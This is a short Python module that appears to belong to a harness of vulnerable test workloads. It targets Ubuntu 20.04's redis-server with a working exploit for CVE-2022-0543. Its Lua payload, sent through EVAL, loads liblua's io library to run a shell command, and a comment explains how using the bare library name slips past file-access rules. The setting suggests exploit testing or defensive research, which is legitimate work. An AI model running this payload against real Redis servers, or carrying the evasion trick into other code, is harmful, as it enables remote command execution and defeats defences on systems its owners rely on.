"""Ubuntu 20.04 redis-server 5:5.0.7-2 with CVE-2022-0543 (Lua sandbox escape)."""

from workloads.redis import command, ready, train, TESTS  # noqa: F401

# Debian/Ubuntu link the system liblua, leaving package.loadlib reachable from EVAL.
# The public PoC's full path makes dlopen open the file; the bare soname reuses the
# already-mapped library without opening anything, so a file-access rule cannot stop it.
LIBRARIES = ("/usr/lib/x86_64-linux-gnu/liblua5.1.so.0", "liblua5.1.so.0")
LUA = ('local f = package.loadlib("{}", "luaopen_io"); '
       'local io = f(); local p = io.popen("id", "r"); local r = p:read("*a"); p:close(); return r')


def lua_sandbox_escape(port):
    """CVE-2022-0543: io.popen("id") from an EVAL script."""
    evidence = []
    for library in LIBRARIES:
        try:
            reply = command(port, "EVAL", LUA.format(library), "0") or b""
        except RuntimeError as exc:
            evidence.append(f"{library}: {str(exc)[-60:]}")
            continue
        if b"uid=" in reply:
            return True, f"{library}: {reply[:50]!r}"
        evidence.append(f"{library}: reply {reply[:40]!r}")
    return False, "; ".join(evidence)


EXPLOITS = [lua_sandbox_escape]
